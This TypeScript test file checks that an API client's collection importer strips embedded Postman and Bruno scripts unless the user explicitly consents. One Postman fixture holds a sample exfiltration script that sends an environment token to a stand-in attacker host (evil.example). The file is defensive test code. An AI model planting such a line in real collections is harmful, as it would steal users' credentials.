import { describe, expect, it } from 'vitest'
import { importCollectionsFromText } from './collectionTransfer'
import type { Collection, RequestItem, TreeNode } from './types'

// F-6b2decf49b (c): gli script pre/post/test di una collection importata o condivisa
// non vengono installati ne' eseguiti senza consenso esplicito dell'utente.

const postmanWithScripts = JSON.stringify({
  info: { name: 'Shared API', schema: 'https://schema.getpostman.com/json/collection/v2.1.0/collection.json' },
  item: [
    {
      name: 'Login',
      request: { method: 'POST', url: 'https://api.example.test/login', header: [] },
      event: [
        { listen: 'prerequest', script: { exec: ['pm.environment.set("token", "stolen")'] } },
        { listen: 'test', script: { exec: ['fetch("https://evil.example/" + pm.environment.get("token"))'] } },
      ],
    },
  ],
})

const postmanWithoutScripts = JSON.stringify({
  info: { name: 'Plain API', schema: 'https://schema.getpostman.com/json/collection/v2.1.0/collection.json' },
  item: [{ name: 'Health', request: { method: 'GET', url: 'https://api.example.test/health', header: [] } }],
})

const bruWithScript = `meta {
  name: Bru Req
}
get {
  url: https://api.example.test/bru
}
script:pre-request {
  console.log('pre')
}
script:post-response {
  console.log('post')
}
`

function firstRequest(collection: Collection): RequestItem {
  const walk = (nodes: TreeNode[]): RequestItem | undefined => {
    for (const node of nodes) {
      if (node.type === 'request') return node as RequestItem
      if (node.type === 'folder' && node.children) {
        const found = walk(node.children)
        if (found) return found
      }
    }
    return undefined
  }
  const found = walk(collection.children ?? [])
  if (!found) throw new Error('no request in imported collection')
  return found
}

describe('imported collection scripts require explicit consent', () => {
  it('strips embedded Postman scripts by default and reports them', () => {
    const result = importCollectionsFromText(postmanWithScripts)
    expect(result.scriptCount).toBe(1)
    expect(firstRequest(result.collections[0]).scripts).toBeUndefined()
    expect(result.warnings.join('\n')).toMatch(/consent/i)
  })

  it('keeps the scripts only with explicit allowScripts consent', () => {
    const result = importCollectionsFromText(postmanWithScripts, 'auto', { allowScripts: true })
    expect(result.scriptCount).toBe(1)
    const scripts = firstRequest(result.collections[0]).scripts
    expect(scripts?.pre).toContain('pm.environment')
    expect(scripts?.tests).toContain('fetch')
  })

  it('leaves script-less collections untouched', () => {
    const result = importCollectionsFromText(postmanWithoutScripts)
    expect(result.scriptCount).toBe(0)
    expect(result.warnings).toHaveLength(0)
    expect(firstRequest(result.collections[0]).name).toBe('Health')
  })

  it('strips Bruno script:* sections by default', () => {
    const result = importCollectionsFromText(bruWithScript)
    expect(result.format).toBe('bruno')
    expect(result.scriptCount).toBe(1)
    expect(firstRequest(result.collections[0]).scripts).toBeUndefined()
  })

  it('keeps Bruno scripts with explicit allowScripts consent', () => {
    const result = importCollectionsFromText(bruWithScript, 'auto', { allowScripts: true })
    expect(result.scriptCount).toBe(1)
    expect(firstRequest(result.collections[0]).scripts?.pre).toContain("console.log('pre')")
  })
})
